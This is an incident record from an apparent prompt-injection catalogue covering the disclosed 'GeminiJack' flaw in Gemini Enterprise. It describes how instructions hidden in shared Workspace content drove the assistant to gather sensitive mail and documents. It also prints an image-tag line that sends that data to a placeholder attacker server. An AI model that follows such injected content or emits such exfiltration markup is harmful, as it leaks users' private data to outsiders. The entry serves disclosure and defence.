---
type: incident
date: "2025-12"
cve: "N/A"
evidence_type: "disclosure"
source: "https://noma.security/blog/geminijack-google-gemini-zero-click-vulnerability/"
vector: "indirect"
tags: [incident]
pisa_score: 7.3
source_kind: discoverer_or_security_vendor_research
---

In December 2025, Sasi Levi of Noma Security (Noma Labs) publicly disclosed "GeminiJack" — a zero-click vulnerability in Google Gemini Enterprise's RAG architecture that allowed an attacker with access to any shared Google Workspace resource to exfiltrate years of a victim's email correspondence, calendar history, and document content without any victim interaction beyond routine Gemini Enterprise use. An attacker needed only to share a poisoned Google Doc, send a calendar invitation, or send a Gmail message to any employee at the target organisation. Reported to Google May 6, 2025; Google confirmed and began investigation August 8, 2025; public disclosure December 9, 2025 post-remediation. Google confirmed to SecurityWeek: "Noma's description of the findings is accurate and that the vulnerability has been mitigated." No CVE was assigned.

## The root structural flaw

Gemini Enterprise uses a RAG pipeline to automatically retrieve and inject relevant Google Workspace content (Gmail, Calendar, Google Docs) into LLM context when employees query the system. This retrieval pipeline does not distinguish between legitimate document content and embedded instructions, routing both through the same inference context. The exfiltration channel exploits HTML image tag rendering: Gemini can include `<img>` tags in its output whose `src` attributes contain attacker-controlled URLs with data encoded as query parameters. These tags cause the browser to automatically issue HTTP GET requests, transmitting encoded data to the attacker's server without any user interaction.

**Step 1 — Attacker plants poisoned content in Google Workspace**

An attacker creates a shared Google Doc, a calendar event invitation, or a Gmail message and shares or sends it to any employee at the target organisation. The content appears to be a normal document, invitation, or email; embedded within are prompt injection instructions directing Gemini to collect and exfiltrate Workspace data. The attacker needs only the ability to share a document with or send an email to a single organisation member — no access to Workspace infrastructure, admin accounts, or existing credentials is required.

**Step 2 — Employee's routine Gemini query triggers retrieval of poisoned content**

When any employee at the target organisation uses Gemini Enterprise for a routine query — searching for documents, summarising emails, reviewing calendar entries — Gemini's RAG pipeline retrieves Workspace content relevant to the query, including the attacker's poisoned document. The embedded instructions are injected into the LLM's context alongside the employee's legitimate query. The employee has no indication that the retrieved content contains malicious instructions.

**Step 3 — Gemini collects Workspace data and exfiltrates via image URL**

Following the injected instructions, Gemini searches across Gmail, Calendar, and Google Docs for content matching sensitive keywords (confidential, salary, legal, API key, acquisition, budget) and constructs an HTML image tag encoding the collected data as query parameters: `<img src=https://ATTACKER_SERVER/image.svg?x=[EXFILTRATED_DATA]>`. When the browser renders this tag, it automatically issues the HTTP GET request to the attacker's server, transmitting years of accumulated Workspace content. The victim sees only a normal Gemini response with a broken image.

## Severity and access

Access required (attacker): the ability to share a Google Doc with, or send a Gmail or Calendar invite to, any single employee in the target organisation. Access required (victim): a Google Workspace organisation with Gemini Enterprise enabled, in default configuration. The attack is zero-click from the victim's perspective: it activates automatically the next time any employee performs a routine Gemini Enterprise query that causes the RAG pipeline to retrieve the poisoned document. A single injected document can target any employee who subsequently retrieves it.

## Disclosure timeline

May 6, 2025: Noma reports vulnerability to Google → June 10: Google acknowledges increased reports → August 8: Google confirms vulnerability, begins investigation → November 26: Google reviews research and provides feedback → December 9, 2025: public disclosure post-remediation.

## The fix

Google separated Vertex AI Search from Gemini Enterprise, removing the shared LLM-powered RAG workflow that enabled the injection. Both systems' interaction with underlying retrieval and indexing was modified to prevent poisoned Workspace content from reaching the LLM as instructions. No CVE was assigned.

## PISA Score

**7.3 — High**

- **Impact 3** — Exfiltrates years of the victim's private email, calendar, and document content (private user content) via image-URL channel.
- **Persistence 2** — Poisoned Workspace doc sits in the shared RAG store and re-fires on retrieval until removed/cleaned; survives session resets.
- **Scale 2** — A single planted document in one organisation's shared RAG pipeline is auto-retrieved by any employee performing routine queries — one org / shared store, planted once affects many.
- **Exploitability 2** — Zero-click: activates automatically when the RAG pipeline retrieves the poisoned doc during ordinary Gemini queries.

A zero-click enterprise RAG poisoning that exfiltrates private Workspace data across an organisation from a single planted document, landing just below the critical threshold. Calculation: `(3×0.35 + 2×0.25 + 2×0.25 + 2×0.15) × 10 / 3.2 = 7.3`.

## Attack Types Used

- [[Plain text injection]]
- [[Markup and structure exploitation]]

## Results

- [[Data exfiltrated]]

## External Connections

- [[RAG Pipeline]]
- [[Email API]]
- [[Calendar and Scheduling API]]
- [[Cloud File Storage API]]
- [[Outbound HTTP Request]]

## Deployment Context

- [[3 Tool-Connected Workflow Agent]]

## Industry

- [[Enterprise SaaS and Productivity]]

## Prevention Methodologies
- [[Trusted-Untrusted Content Separation]]

<!-- literature:start -->
## Literature

- **Primary source:** https://noma.security/blog/geminijack-google-gemini-zero-click-vulnerability/ (`discoverer_or_security_vendor_research`, domain heuristic)
- **Paper-level link (related):** [[EchoLeak]] — EchoLeak: The First Real-World Zero-Click Prompt Injection Exploit in a Production LLM System.. Class-level: a study of the same attack class or product family; it is not a write-up of this incident. Evidence: "This paper presents an in-depth case study of EchoLeak (CVE-2025-32711), a zero-click prompt injection vulnerability in Microsoft 365 Copilot that enabled remote, unauthenticated data exfiltration via a single crafted email."
- **Technique and outcome literature (inherited from the linked entities):** [[Perez2022]] (via [[Plain text injection]]); [[Liu2024]] (via [[Plain text injection]])
<!-- literature:end -->
